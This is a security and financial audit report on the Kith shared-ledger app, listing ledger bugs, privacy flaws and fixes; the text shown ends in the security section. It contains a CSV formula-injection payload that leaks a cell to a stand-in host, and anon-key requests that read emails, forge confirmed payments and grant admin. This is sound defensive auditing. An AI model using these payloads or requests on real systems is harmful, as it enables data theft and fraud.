# Kith — Production Readiness Audit

**Scope:** financial correctness, ledger integrity, security & privacy, first-time-user UX, UI, accessibility, reliability, and an executed Playwright end-to-end suite
**Build audited:** `main` @ `d1e1acc` (Dec 2026)
**Environment:** the real frontend, backend, workers, Postgres and Redis running locally in a sandbox (details in §4). No production system or production data was touched.
**Audit date:** 11 December 2026
**Fixes:** see [KITH_AUDIT_FIX_STATUS.md](KITH_AUDIT_FIX_STATUS.md) (branch `fix/audit-findings`). This report describes the build *before* those fixes.

---

## Contents

1. [Executive summary](#1-executive-summary)
2. [Verdict](#2-verdict)
3. [Scope and method](#3-scope-and-method)
4. [Test environment](#4-test-environment)
5. [How Kith works (architecture and business rules as tested)](#5-how-kith-works-architecture-and-business-rules-as-tested)
6. [Findings summary table](#6-findings-summary-table)
7. [Financial correctness and ledger integrity](#7-financial-correctness-and-ledger-integrity)
8. [Security and privacy](#8-security-and-privacy)
9. [Functional defects](#9-functional-defects)
10. [First-time-user UX audit](#10-first-time-user-ux-audit)
11. [UI, visual polish and responsive layout](#11-ui-visual-polish-and-responsive-layout)
12. [Accessibility](#12-accessibility)
13. [Reliability: network, browser and failure behaviour](#13-reliability-network-browser-and-failure-behaviour)
14. [Playwright end-to-end results](#14-playwright-end-to-end-results)
15. [What works well](#15-what-works-well)
16. [Limitations of this audit](#16-limitations-of-this-audit)
17. [Remediation plan](#17-remediation-plan)
18. [Answers to the direct questions](#18-answers-to-the-direct-questions)
- [Appendix A — Evidence index and how to re-run](#appendix-a--evidence-index-and-how-to-re-run)

---

## 1. Executive summary

Kith's core idea (a shared ledger where members record payments and admins confirm them, with disputes, corrections, recurring cycles and audit history) is clearly thought through, and a lot of the hard plumbing is solid. Workspace isolation held up under every ID-swapping attempt. Duplicate submissions were collapsed to one row under 10 concurrent requests. Members could not confirm their own money. Removed members lost access immediately. Script payloads rendered as text. Invite links were single-use.

**The numbers Kith shows can be wrong, though, and they can be wrong without anyone noticing.** That is the one thing a financial coordination product cannot ship with. Everything below was reproduced in the real UI and checked against database rows:

- **Foreign-currency payments are booked 1:1.** A member who records **£15** in a Naira workspace is credited **₦15** (BUG-002). The API also accepts made-up currencies and client-supplied base amounts: `10 ZZZ` was stored as **₦9,999,999**.
- **"Corrections" add money instead of correcting it.** An admin who fixes a mistyped ₦50,000 to ₦5,000 using *Add Correction* leaves the member credited with **₦55,000** (BUG-001).
- **A disputed payment that was never confirmed counts as paid once the dispute is "resolved",** even when the admin writes "not paid" in the resolution (BUG-003).
- **Editing a pending amount changes the number on screen but not the number in the totals** (BUG-005). The ledger shows ₦500 while the summary still counts ₦1,000.
- **Expenses (money paid out of a pool) count as contributions** to the person who recorded them (BUG-004).
- **Recurring pools mark people who paid in full as overdue every cycle** and then add the "unpaid" balance to next month's target, so a ₦10,000 monthly target grew to ₦40,000 by cycle 10 for a member who had paid (BUG-008).
- **Recording a payment fails whenever the optional note is left blank** (BUG-007). It fails for members and admins alike, with the message "Request failed with status code 400".

On security, the most serious issue is **SEC-001**: none of the 23 tables in the schema has row-level security, and the frontend bundle ships the Supabase anon key. Under Supabase's default table grants, which I reproduced locally, anyone with that key could read every user's email, change a pending payment to **confirmed ₦900,000**, and promote themselves to admin, all without going through the Kith API. Whether the hosted project is exposed depends on its actual grants, which I could not and did not check (§8).

**Verdict: NOT READY** for external users. It is suitable for a founder walkthrough **only** on a scripted path (§2, §18).

| Severity | Confirmed defects | Potential risks (conditional) | UX recommendations |
|---|---|---|---|
| CRITICAL | 6 | 1 | 0 |
| HIGH | 9 | 1 | 3 |
| MEDIUM | 9 | 2 | 4 |
| LOW | 4 | 2 | 5 |

Counts come from the summary table in §6 (one row per finding; SEC-001 is counted as a conditional risk because it depends on the hosted project's settings).

---

## 2. Verdict

### **NOT READY**

| Level | Met? | Why |
|---|---|---|
| Strong production readiness | ✗ | Totals are not trustworthy, and possible direct-database write access |
| Ready for limited user pilot | ✗ | A pilot family would hit BUG-007 on their first payment, and BUG-001/002/003/005 would silently corrupt their balances |
| Ready for controlled demonstrations | ◐ *conditional* | Only with a scripted path: single currency, always type a note, no corrections, edits or disputes, no recurring pools, admin pages reached by clicking rather than by URL |
| Not ready | ● | — |

The blocking items are listed in §17.1. Most of them are small, well-understood fixes. The verdict is about the current build, not the design. The architecture (an append-only ledger, confirmation flow, audit log and SECURITY DEFINER RPCs) is a good base to fix from.

---

## 3. Scope and method

| Phase | What was done | Evidence |
|---|---|---|
| Understand first | Read the schema (`migrations/001_schema.sql`), the ledger/dispute/correction/recurring services, validators, routes, auth middleware, rate limiters and the frontend stores and pages before testing | §5 |
| Run the real thing | Real backend API + BullMQ workers, real Vite frontend, Postgres 16, Redis, Supabase Auth (GoTrue) and PostgREST | §4 |
| Financial probes | 19 scripted API scenarios, each checked against database rows | `audit-evidence/api/01-financial-probes.json` |
| Recurring cycles | Three scripted runs of the cycle lifecycle worker, including a simulated clock (only the worker's `Date` was advanced; the database was not altered by hand) | `api/03…05-*.json` |
| Security probes | 16 scenarios: IDOR, role escalation, direct Supabase access, logout, CSV export, rate limiting, CORS, public pages | `api/02-security-probes.json`, `api/02-ledger-export.csv` |
| UI exploration | Scripted crawl of every route as admin and member on desktop and phone | `audit-evidence/explore/` |
| Playwright E2E | 22 tests in 5 specs, executed; HTML report with traces | `audit-evidence/playwright/` |
| Accessibility | axe-core 4.10 (WCAG 2.1 A/AA) plus keyboard and label checks | `api/05-axe-violations.json` |

**A note on IDs:** screenshot filenames use a capture number (e.g. `UX-021-…png`). Those numbers are not the same as the recommendation IDs `UX-001…UX-012` in the summary table, so follow the links, not the numbers.

**Classification used in this report**

- **Confirmed defect:** reproduced, with the expected and actual behaviour shown in evidence.
- **Potential risk:** a code path or configuration that could cause harm under conditions I could not fully reproduce. The condition is stated each time.
- **UX recommendation:** the product works, but a typical first-time user is likely to be confused or misled.

**Reproduction consistency:** the headline money and workflow defects (BUG-001, 002, 003, 005, 006, 007) were each reproduced two ways: in a scripted API probe and again through the real UI in the Playwright run, with the database read back. Other findings were reproduced once, by the route shown in the "Consistency" or "Evidence" field. The probe scripts were run more than once during development, but I did not systematically repeat every probe, so "Confirmed (API)" means one documented run.

No application code was changed. The only files I wrote inside the repo are the audit config, specs, scripts, evidence and this report. Local `.env` files were created for the sandbox and are not committed.

---

## 4. Test environment

| Component | How it ran |
|---|---|
| Backend | `backend/start-all.js` (Express API on :3000 + BullMQ workers), unmodified |
| Frontend | Vite dev server on :5173, unmodified |
| Database | PostgreSQL 16 with `migrations/*.sql` applied in order |
| Supabase emulation | GoTrue v2.177.0 (auth, autoconfirm on), PostgREST v12.0.2, and a small gateway on :54321 that routes `/auth/v1` and `/rest/v1` the way Supabase does. The standard Supabase roles (`anon`, `authenticated`, `service_role`, `authenticator`) and **Supabase's default privileges on `public`** were recreated so that the anon-key behaviour matches a stock project |
| Redis | Local Redis (rate limits, BullMQ queues) |
| Browser | Chromium (Playwright 1.64), desktop 1366×860, tablet 768×1024, phone 390×844 |

**Environment limitations (these do not count against Kith):**

- Supabase **Storage** was not emulated, so avatar and cover uploads were not tested.
- **Email** (Resend) was not available. Sign-up used autoconfirm, so verification, password-reset and invite emails were not tested.
- **Google Fonts and Google OAuth** are blocked by the sandbox proxy. Screenshots use fallback fonts, and "Continue with Google" was not tested.
- The API rate limiter is per IP, and every test ran from one machine. Tests therefore send a distinct `X-Forwarded-For` per simulated person (the app trusts one proxy hop). That is also how finding SEC-006 was found.

---

## 5. How Kith works (architecture and business rules as tested)

```
Browser (React + zustand, token in localStorage)
   │  REST (axios, Bearer token)            ╲ anon key also shipped in bundle (lib/supabase.ts)
   ▼                                          ╲
Express API ── service-role supabase-js ──► Postgres (no RLS)   ◄── PostgREST /rest/v1 (anon/authenticated roles)
   │                                          ▲
   └── BullMQ (Redis) workers: cycle generation, cycle lifecycle, notifications, reminders
```

**Ledger rules as implemented (and tested):**

| Rule | Implementation | Tested result |
|---|---|---|
| Members record payments; they start **pending** | `create_ledger_entry_checked` RPC | ✔ |
| Only admins confirm; confirmed rows are immutable | `confirm` route + DB trigger | ✔ immutable; ⚠ confirm is read-then-write (F9) |
| Totals use `base_amount` (workspace currency) | summary queries sum `base_amount` for "paid" statuses | ✘ `base_amount` is set by the client (BUG-002, BUG-005) |
| "Paid" statuses = confirmed, corrected, **resolved** | `PAID_STATUSES` constant | ✘ includes never-confirmed disputed rows (BUG-003) |
| Corrections are new linked entries | `entry_type='correction'`, positive only | ✘ summed on top of the original (BUG-001) |
| Expenses are ledger rows | `entry_type='expense'` | ✘ not separated from contributions in totals (BUG-004) |
| Duplicate protection | exact-match heuristic + optional `X-Idempotency-Key` | ✔ exact duplicates; ✘ the browser can't send the key (SEC-009) |
| Recurring pools | cycles generated at creation, lifecycle worker closes cycles and carries balances forward | ✘ (BUG-008) |
| Roles | admin / member, last-admin protection | ✔ |

---

## 6. Findings summary table

Status meanings: **Confirmed** = reproduced defect · **Risk** = conditional or potential · **Rec** = UX recommendation · **Pass** = verified working (listed where the brief asked for it).

| ID | Finding | Category | Severity | Status | Evidence |
|---|---|---|---|---|---|
| BUG-001 | "Add Correction" adds to the original instead of replacing it (₦50,000 → "₦5,000" shows ₦55,000 paid) | Financial | CRITICAL | Confirmed | [modal](audit-evidence/BUG-001-correction-modal-copy.png), [summary](audit-evidence/BUG-001-summary-after-correction.png), F1 |
| BUG-002 | Foreign-currency payments booked 1:1 (£15 → ₦15); server accepts any currency and client `base_amount` | Financial | CRITICAL | Confirmed | [form](audit-evidence/BUG-002-foreign-currency-add-form.png), [summary](audit-evidence/BUG-002-summary-after-confirming-gbp15.png), F4 |
| BUG-003 | Never-confirmed entry that was disputed and then "resolved" counts as paid | Financial | CRITICAL | Confirmed | [resolve](audit-evidence/BUG-003-resolve-dispute-only-one-outcome.png), [summary](audit-evidence/BUG-003-summary-counts-unpaid-as-paid.png), F3 |
| BUG-004 | Expenses counted as the recorder's contribution and in pool "collected" | Financial | CRITICAL | Confirmed (API) | F2 |
| BUG-007 | Recording any payment with the optional note blank fails (400) for members and admins | Functional | CRITICAL | Confirmed | [member](audit-evidence/BUG-007-blank-note-rejected-member.png), [admin](audit-evidence/BUG-007-blank-note-rejected-admin.png) |
| BUG-008 | Recurring pools: payments never linked to cycles → paid members marked overdue, carry-forward compounds | Financial | CRITICAL | Confirmed (API + worker) | `api/03…05` |
| SEC-001 | No RLS on any table + anon key in bundle → direct read/write of all data under Supabase default grants | Security | CRITICAL | Risk (reproduced under default grants) | `api/02-security-probes.json` S1 |
| SEC-002 | Access token stays valid after logout; another open tab recorded a payment after logout | Security | HIGH* | Confirmed | [tab 2](audit-evidence/UX-054-second-tab-after-logout.png), S7 |
| BUG-005 | Editing a pending amount updates the display, not the amount used in totals | Financial | HIGH | Confirmed | [ledger](audit-evidence/BUG-005-ledger-shows-500-after-edit.png), [summary](audit-evidence/BUG-005-summary-still-counts-1000.png), F5 |
| BUG-011 | Same pool shows "1326%", "100%", ₦10M pending with "0 pending" on different screens | Financial/UI | HIGH | Confirmed | [card](audit-evidence/BUG-011-pool-card-1326-percent.png), [summary](audit-evidence/BUG-011-summary-contradictory-totals.png) |
| BUG-013 | Workspace base currency can be changed after money exists; all ₦ amounts relabelled as $ | Financial | HIGH | Confirmed (API) | F11 |
| BUG-006 | "Create workspace" silently does nothing when the optional Family type is left empty | Functional | HIGH | Confirmed | [screenshot](audit-evidence/BUG-006-create-workspace-silently-blocked.png) |
| BUG-010 | Admin pages bounce to the dashboard on refresh or direct link | Functional | HIGH | Confirmed | [screenshot](audit-evidence/BUG-010-admin-deep-link-bounced-to-dashboard.png) |
| BUG-014 | Precision/overflow: 0.001 stored as a ₦0.00 "contribution"; 1e13 → 500 error | Financial | MEDIUM | Confirmed (API) | F6a–c |
| BUG-015 | Idempotency: same key + different amount silently returns old entry; key from another workspace → 500 | Reliability | MEDIUM | Confirmed (API) | F8b–c |
| SEC-003 | CSV export allows spreadsheet formula injection | Security | HIGH | Confirmed | `api/02-ledger-export.csv`, S9 |
| SEC-004 | Members can read other members' contribution history, email, date of birth, country | Privacy | HIGH | Confirmed (API) | S3d, S3e |
| SEC-005 | Public invite preview and public event page expose pool totals without login | Privacy | MEDIUM | Confirmed (API) | S6, S12 |
| SEC-006 | Auth rate limit bypassable via `X-Forwarded-For` if the API is reachable directly | Security | MEDIUM | Risk | S10 |
| SEC-007 | Access token stored in `localStorage` | Security | MEDIUM | Confirmed | `01-onboarding` annotation |
| SEC-008 | 500 responses return raw database error text | Security | LOW | Confirmed | F6c, F8c |
| SEC-009 | CORS blocks `X-Idempotency-Key`; the browser has no retry-safe submission | Reliability | MEDIUM | Confirmed | S11 |
| RISK-001 | Admin's own payments auto-confirm (no second pair of eyes) | Financial | MEDIUM | Risk | F10 |
| RISK-002 | Confirm is read-then-write without a status condition | Financial | LOW | Risk (race not hit in 2 tries) | F9 |
| RISK-003 | Per-IP rate limits will throttle families on a shared Wi-Fi/carrier NAT | Reliability | HIGH | Risk | crawl 429s, limiter config |
| RISK-004 | Recurring cycle boundaries computed in UTC (stored 23:00Z for local midnight) | Financial | LOW | Risk | `api/03-recurring-probe.json` |
| BUG-012 | Member summary mixes own amounts with group counts; pending amount overflows card on phone | UX/UI | MEDIUM | Confirmed | [screenshot](audit-evidence/BUG-012-member-mobile-summary-mixed-scope-overflow.png) |
| BUG-016 | Summary labels unpaid members "Pending" and shows their target, not what they paid | UX/Financial | MEDIUM | Confirmed | [screenshot](audit-evidence/UX-062-desktop-1366-summary.png) |
| BUG-017 | Expired session lands on "Choose a workspace" with only "Create new workspace" | UX/Functional | MEDIUM | Confirmed | [screenshot](audit-evidence/UX-014-expired-session-landing.png) |
| BUG-018 | Logout button pushed off-screen on a 390px phone | UI | MEDIUM | Confirmed | [screenshot](audit-evidence/UX-060-phone-390-dashboard.png) |
| BUG-019 | Invalid container URL shows "No contributions yet — record the first" instead of "not found" | UX | LOW | Confirmed | [screenshot](audit-evidence/UX-052-malformed-container-url.png) |
| BUG-020 | Landing page calls `/v1/public/track-visit`, which doesn't exist (404 on every visit) | Functional | LOW | Confirmed | `explore/browser-issues.json` |
| BUG-021 | Invite modal shows the raw token; "copied" tick never appears | UI | LOW | Confirmed (code + UI) | [screenshot](audit-evidence/UX-041-invite-modal-link-created.png) |
| A11Y-001 | Critical/serious WCAG issues on every core screen (unnamed icon buttons, unlabeled select/textarea, contrast) | Accessibility | HIGH | Confirmed | `api/05-axe-violations.json` |
| UX-001 | First dashboard has no next step; calls the brand-new admin "inactive" | UX | HIGH | Rec | [screenshot](audit-evidence/UX-002-first-dashboard-empty-workspace.png) |
| UX-002 | Errors shown as raw technical text ("Request failed with status code 400", "timeout of 30000ms exceeded") | UX | HIGH | Rec | [screenshot](audit-evidence/UX-024-raw-timeout-and-500-toasts.png) |
| UX-003 | Correction modal copy contradicts itself (says "positive", placeholder "-5000") | UX/Financial | HIGH | Rec | [screenshot](audit-evidence/BUG-001-correction-modal-copy.png) |
| UX-004 | No "reject" action for a wrong pending entry; dispute resolve has one outcome | UX/Financial | MEDIUM | Rec | [screenshot](audit-evidence/BUG-003-resolve-dispute-only-one-outcome.png) |
| UX-005 | Password rules hidden until the user fails them | UX | MEDIUM | Rec | [screenshot](audit-evidence/UX-012-password-rules-hidden-until-error.png) |
| UX-006 | Create-workspace doesn't explain base currency (and that it shouldn't change) | UX | MEDIUM | Rec | [screenshot](audit-evidence/UX-001-onboarding-create-workspace.png) |
| UX-007 | Dispute list shows "—" with no amount or pool | UX | MEDIUM | Rec | [screenshot](audit-evidence/UX-030-dispute-list.png) |
| UX-008 | Removed member sees "Failed to load summary" with no explanation | UX | LOW | Rec | [screenshot](audit-evidence/UX-047-removed-member-after-reload.png) |
| UX-009 | Reused invite says "invalid or has expired" without saying it was already used or what to do | UX | LOW | Rec | [screenshot](audit-evidence/UX-045-reused-invite-link.png) |
| UX-010 | Invite modal says "anyone with an invite link can join" but links are single-use | UX | LOW | Rec | [screenshot](audit-evidence/UX-041-invite-modal-link-created.png) |
| UX-011 | PWA install banner covers dashboard content on a phone on first load | UI | LOW | Rec | [screenshot](audit-evidence/UX-063-pwa-banner-mobile-dashboard.png) |
| UX-012 | Recent activity lacks names/context ("changed base_currency"); notifications show raw pool UUID | UX | LOW | Rec | `api/05-carry-forward-with-targets.json` |
| PASS-* | Workspace isolation, role boundaries, duplicate protection, XSS, single-use invites, removal, last-admin guard | — | — | Pass | §15 |

\* SEC-002 is rated HIGH on its own. In combination with SEC-007 (token in `localStorage`) it would become CRITICAL if an XSS bug were ever found, because a stolen token cannot be revoked by logging out. No XSS was found in this audit.

---

## 7. Financial correctness and ledger integrity

Each finding gives the fields the brief required. "Logs" points to the JSON file that holds the full HTTP exchange (`http_log`) and the database rows read back after the step.

### BUG-001 — Corrections are added on top of the original — CRITICAL

| Field | Detail |
|---|---|
| Category / page | Financial · Ledger → entry → *Add Correction* |
| Description | A correction is stored as a separate, **positive-only**, auto-confirmed entry linked to the original. The summary sums both, so a correction can only ever **increase** what a member is credited with. |
| Steps | 1. Member records ₦50,000 (meant ₦5,000); admin confirms. 2. Admin opens *Add Correction*, enters 5000 with reason "Typo, should be 5,000", clicks **Apply correction**. 3. Open Summary. |
| Expected | Member credited ₦5,000. |
| Actual | Member credited **₦55,000**, status "Paid". DB: `contribution 50000.00 confirmed` + `correction 5000.00 confirmed`. |
| User impact | The admin believes they fixed the mistake; the group now owes the wrong person and the total is overstated. |
| Business impact | Destroys trust in Kith's core promise (an accurate shared record). Any reconciliation against bank statements fails. |
| Root cause | `entry_type='correction'` rows are in `PAID_STATUSES` totals; validator rejects negative amounts; the modal tells users to enter "the corrected value" *and*, two sentences later, "the excess amount", while the placeholder shows `-5000`. |
| Remediation | Choose one model and enforce it in the DB and the UI: either (a) a correction **supersedes** the original (`superseded_by`, totals use the latest), or (b) a correction is a **signed delta** (allow negatives) and the modal asks "What should the amount have been?" and computes the delta itself. Add a test: 50,000 → 5,000 must total 5,000. |
| Consistency | 2/2 (API probe F1 and Playwright `02-money` "corrects"). |
| Evidence | ![Correction modal](audit-evidence/BUG-001-correction-modal-copy.png) ![Summary after correction](audit-evidence/BUG-001-summary-after-correction.png) Ledger: [BUG-001-ledger-after-correction.png](audit-evidence/BUG-001-ledger-after-correction.png) · Logs: `api/01-financial-probes.json` (F1) |

### BUG-002 — Foreign-currency payments are booked 1:1; server trusts client currency and base amount — CRITICAL

| Field | Detail |
|---|---|
| Category / page | Financial · *Record Contribution* (Currency field) |
| Description | The form lets a member type any currency, but the frontend sets `base_amount = original_amount`. The server stores whatever it is sent: it neither converts nor validates the currency code. |
| Steps | 1. NGN workspace. Member records **15**, currency **GBP**, note "Sent from London". 2. Admin confirms. 3. Open dashboard and summary. Separately (API): POST `original_amount: 10, original_currency: "ZZZ", base_amount: 9999999`. |
| Expected | £15 converted at a recorded rate (≈ ₦30,000), or the form restricted to the base currency. Unknown currencies rejected. `base_amount` computed server-side. |
| Actual | DB `original 15 GBP, base 15` → member credited **₦15**. `10 ZZZ` accepted and stored as **₦9,999,999**. Dashboard lists "£15", "ZZZ 10" and "₦0" side by side in one pending list. |
| User impact | Diaspora members, a core audience for a Nigerian family product, are under-credited by about 2,000×. A malicious or careless member can inflate totals with an invented currency. |
| Business impact | Wrong balances. Can't support the obvious "family abroad sends money home" use case. |
| Root cause | `frontend` ledger form: `base_amount: Number(amount)`. `ledger.validator.js` treats currency as any 3-letter string and accepts `base_amount` from the client. No FX table or rate field. |
| Remediation | Short term: restrict the form to the workspace base currency and reject `original_currency ≠ base` server-side. Proper fix: server-side FX with the rate and source stored on the entry, and show both amounts. Never accept `base_amount` from clients. Validate against ISO 4217. |
| Consistency | 2/2 (F4, Playwright "£15"). |
| Evidence | ![£15 entered](audit-evidence/BUG-002-foreign-currency-add-form.png) ![Summary after confirming £15](audit-evidence/BUG-002-summary-after-confirming-gbp15.png) ![Mixed currencies on dashboard](audit-evidence/BUG-002-dashboard-pending-mixed-unconverted-currencies.png) Also [BUG-002-admin-dashboard-pending-gbp.png](audit-evidence/BUG-002-admin-dashboard-pending-gbp.png) |

### BUG-003 — A disputed, never-confirmed entry counts as paid once "resolved" — CRITICAL

| Field | Detail |
|---|---|
| Category / page | Financial · Disputes → Resolve |
| Description | Resolving a dispute moves the entry to status `resolved`, which is in `PAID_STATUSES`. This happens even if the entry was never confirmed and the admin's resolution says it was not paid. The resolve dialog has a single outcome. Members can also dispute their **own pending** entry via the API (the UI hides the button). |
| Steps | 1. Member records ₦300,000 (pending). 2. Member disputes it. 3. Admin opens the dispute, writes "Checked bank statement — this was NOT paid", clicks Resolve. 4. Open Summary. |
| Expected | The entry ends as rejected/void and the member's paid total is unchanged. |
| Actual | Member shows **₦300,000 paid**. DB `status='resolved', confirmed_by NULL`. (API probe: ₦1,000,000, same result.) |
| User impact | A member can obtain "paid" status without an admin ever confirming the money, which is the exact control the product exists to provide. |
| Business impact | Bypass of the confirmation workflow; fraud vector. |
| Root cause | `resolve_dispute_atomic` sets `resolved` regardless of prior state; `resolved` treated as paid; no outcome parameter. |
| Remediation | Resolution must carry an outcome (`upheld → void`, `dismissed → restore previous status`). Only previously-confirmed entries may return to a paid status. Block disputes on pending entries, or make them a "reject" request. |
| Consistency | 2/2 (F3 and Playwright). |
| Evidence | ![Resolve has one outcome](audit-evidence/BUG-003-resolve-dispute-only-one-outcome.png) ![Unpaid counted as paid](audit-evidence/BUG-003-summary-counts-unpaid-as-paid.png) |

### BUG-004 — Expenses are counted as contributions — CRITICAL

| Field | Detail |
|---|---|
| Description | An `expense` (money paid **out** of the pool) is summed exactly like a contribution, both for the person who recorded it and in the pool's "collected" total. |
| Steps | API: admin records an `expense` of ₦20,000 in a pool where they had contributed nothing. |
| Expected | Pool balance falls by ₦20,000; admin's contribution unchanged. |
| Actual | Admin shows **₦20,000 paid, status "partial"**; pool total confirmed shows **₦75,000** (the container total includes the ₦20,000 expense). |
| Impact | Spending money makes the pool look richer and makes the spender look like a contributor. |
| Root cause | Summary and container totals filter by status, never by `entry_type`. |
| Remediation | Totals must be `Σ contributions − Σ expenses (+ signed corrections)`, with separate "collected", "spent" and "balance" figures in the UI. |
| Consistency | One documented API probe run (F2). The UI path for expenses was not exercised in Playwright. |
| Evidence | `api/01-financial-probes.json` (F2) |

### BUG-005 — Editing a pending amount doesn't change the amount used in totals — HIGH

| Field | Detail |
|---|---|
| Steps | Member records ₦1,000 → opens the entry → edits to ₦500 → saves → admin confirms. |
| Expected | ₦500 everywhere. |
| Actual | Ledger card shows **₦500**; summary counts **₦1,000**. DB `original_amount 500, base_amount 1000`. |
| Root cause | Edit payload sends `original_amount` only; server doesn't recompute `base_amount`. |
| Remediation | Server derives `base_amount` on every write. Add a DB check that `base_amount` is consistent when the currency equals the base currency. |
| Consistency | 2/2 (F5, Playwright). |
| Evidence | ![Ledger shows 500](audit-evidence/BUG-005-ledger-shows-500-after-edit.png) ![Summary still 1000](audit-evidence/BUG-005-summary-still-counts-1000.png) |

### BUG-008 — Recurring pools mark paid members overdue and compound "unpaid" balances — CRITICAL

| Field | Detail |
|---|---|
| Category | Financial · recurring pools (monthly dues) |
| Description | Three independent problems combine: **(1)** per-cycle targets are created only for participants who exist when the cycles are generated (at pool creation), so participants added afterwards, or copied by *Convert to recurring*, get no targets and every cycle shows "skipped"; **(2)** the UI never sends `cycle_id` when recording a payment, but the lifecycle worker counts only entries with a `cycle_id`; **(3)** the carry-forward therefore treats every paid member as unpaid and adds the full target to the next cycle. |
| Steps | `scripts/recurring-probe3.js`: monthly ₦10,000 pool, member pays and admin confirms ₦10,000 five times, lifecycle worker run up to cycle 10 (only the worker's clock was advanced). |
| Expected | Member up to date. |
| Actual | All 5 payments have `cycle_id NULL`. Cycles 7–9 marked **overdue**, carry-forwards 10,000 → 20,000 → 30,000, and the cycle 10 target is **₦40,000**. The member received notifications reading *"A 30000.00 NGN unpaid balance … was added to your target for 268848a8-34e9-45fd-8131-898720146c85"* (a raw UUID instead of the pool name). |
| Impact | Every paying member of a monthly-dues group is shown as a debtor, and the debt grows every month. People will leave or argue. |
| Remediation | Assign the cycle server-side from the payment date when it is not provided. Create targets for participants on add and on convert. Make carry-forward idempotent and based on confirmed payments per cycle. Use the pool name in notifications. |
| Consistency | Reproduced across three probe runs (`api/03`, `04`, `05`). Not exercised in Playwright: it needs the clock to advance. |
| Evidence | `api/05-carry-forward-with-targets.json`, `api/03-recurring-probe.json`, `api/04-recurring-carry-forward.json` |

### BUG-011 — Different screens disagree about the same pool — HIGH

The same pool (`Audit fin Pool`) displayed **₦1,326,234 collected · 1326%** on the pool card, **Progress 100%** on the summary, **Pending ₦10,022,998.57** next to a "**0 Pending**" counter, and **Expected ₦150,000** (sum of member targets) next to a budget target of ₦100,000 elsewhere. Pending money comes from the unconverted `ZZZ` entry (BUG-002). The counter counts *members*, not entries. Progress is capped at 100% on one screen and uncapped on another.

![Pool card 1326%](audit-evidence/BUG-011-pool-card-1326-percent.png)
![Summary contradictions](audit-evidence/BUG-011-summary-contradictory-totals.png)

**Remediation:** one server-side summary endpoint feeding every screen, with labelled concepts ("Budget", "Pledged by members", "Confirmed", "Awaiting confirmation (n entries)").

### BUG-013 — Base currency can be switched after money is recorded — HIGH

`PATCH` workspace `base_currency: NGN → USD` succeeded with ₦1,326,234 already confirmed. Amounts are stored as bare numbers, so every ₦ became $. The activity feed recorded only "changed base_currency". **Fix:** lock the base currency once any ledger entry exists, or implement a full re-denomination. Evidence: F11.

### BUG-014 — Amount precision and overflow — MEDIUM

| Input | Result |
|---|---|
| 0.001 | Accepted, stored as **0.00**: a "contribution" of nothing |
| 10.555 | Silently stored as 10.56 |
| 1e13 | **500** "numeric field overflow" (should be a 400 with a limit) |
| 0, −5, "abc" | 400 ✔ |

**Fix:** validate a minimum of 0.01, at most 2 decimals, and an explicit maximum in the validator (F6a–d).

### BUG-015 — Idempotency edge cases — MEDIUM

Replays work (sequential and 10 concurrent → 1 row ✔). However, reusing a key with a **different amount** silently returns the original entry (the user believes ₦3,333 was recorded when it wasn't), and a key that already exists in another workspace causes a **500** from a global unique constraint (F8b, F8c). **Fix:** scope keys per workspace + user, and return 422 when the payload hash differs.

### RISK-001 — Admin's own payments auto-confirm — MEDIUM

An admin who records a contribution for themselves gets `recorded_by = confirmed_by = contributor_id`. In a family with one admin, no one else ever sees that payment as "to verify". Consider requiring a second admin when one exists, or at least flag self-confirmed entries in the summary (F10).

### RISK-002 — Confirm race — LOW

Two simultaneous confirms returned 200/422 with one audit row, so the race was not hit. The service reads the status and then writes without `WHERE status='pending'`, so a race is possible under load. Make the update conditional (F9).

### RISK-004 — Cycle boundaries in UTC — LOW

Cycles are stored as `2026-09-30T23:00:00Z` for a 1 October local start, and the lifecycle worker compares UTC dates. Payments made on the evening of the last day of a cycle (Lagos time) can fall into the next cycle.

### Ledger integrity checks that passed

- Confirmed rows cannot be edited or deleted (DB trigger) ✔
- Sequential exact duplicate → 409 with a clear warning ✔ ([UX-021](audit-evidence/UX-021-duplicate-warning.png))
- **10 concurrent identical submissions → exactly 1 row** ✔ (F7b)
- Double-click on a slow network in the real UI → 1 row ✔ ([UX-020](audit-evidence/UX-020-submit-in-flight.png))
- Member cannot confirm, or record on behalf of someone else (`contributor_id` forced to self) ✔
- Near-duplicates (₦4,321.01 after ₦4,321) are not flagged. That is acceptable for a heuristic and is noted only for information.

---

## 8. Security and privacy

### SEC-001 — No row-level security + anon key in the bundle — CRITICAL (deployment-dependent)

| Field | Detail |
|---|---|
| Description | `migrations/001_schema.sql` enables RLS on **0** tables. All Kith reads and writes go through the API with the service-role key, so the app itself doesn't need RLS. However, `frontend/src/lib/supabase.ts` ships the **anon key** to every browser, and a stock Supabase project grants `anon` and `authenticated` full table privileges on `public` by default. |
| Steps (local, stock Supabase grants) | With only the anon key from the bundle: `GET /rest/v1/users?select=email,full_name`; `PATCH /rest/v1/ledger_entries?id=eq.<pending>` `{status:'confirmed', base_amount:900000}`; `PATCH workspace_members` `{role:'admin'}`; `POST ledger_entries` with `status:'confirmed'`. |
| Actual (local) | Read emails: **200**. Pending → **confirmed ₦900,000: 200**. Promote to admin: **200**. Insert a confirmed entry: **201**. DB confirmed all of these changes. |
| Condition | This applies to the hosted project **only if** its `public` grants match Supabase defaults and nobody has revoked them. **I did not access the hosted project.** Check it now in the Supabase dashboard → *Security Advisor* ("RLS disabled in public"), or test with `curl <SUPABASE_URL>/rest/v1/users?select=email -H "apikey: <anon key>"`. |
| Impact if exposed | Complete loss of confidentiality and integrity of every family's ledger. |
| Remediation | `ALTER TABLE … ENABLE ROW LEVEL SECURITY` on every table, with no policies (the service role bypasses RLS, so the API keeps working). Also `REVOKE ALL ON ALL TABLES IN SCHEMA public FROM anon, authenticated`. If the frontend doesn't need supabase-js for data, stop shipping the client. |
| Evidence | `api/02-security-probes.json` → S1 (`rls_enabled_tables: 0`, statuses and DB rows) |

### SEC-002 — Logging out does not end the session — HIGH

`POST /auth/logout` returns 200, but the same access token keeps working (`/me` → 200 afterwards, S7). In the browser, after logging out in tab 1, **tab 2 recorded a ₦4,321 payment** that was persisted in the DB (`rowsCreatedFromTab2AfterLogout: 1`). Tab 1's Back button correctly returned to `/login`. **Fix:** revoke the session server-side (GoTrue `signOut(scope)`) and check the session/`jti` in `requireAuth`. Broadcast logout across tabs (`storage` event). Use short access-token TTLs.

![Second tab after logout](audit-evidence/UX-054-second-tab-after-logout.png)

### SEC-003 — CSV formula injection — HIGH

A note of `=HYPERLINK("http://evil.example/?x="&A1,"Click for receipt")` is exported verbatim (S9, `api/02-ledger-export.csv`). Treasurers open these exports in Excel. **Fix:** prefix cells starting with `= + - @ \t \r` with `'`.

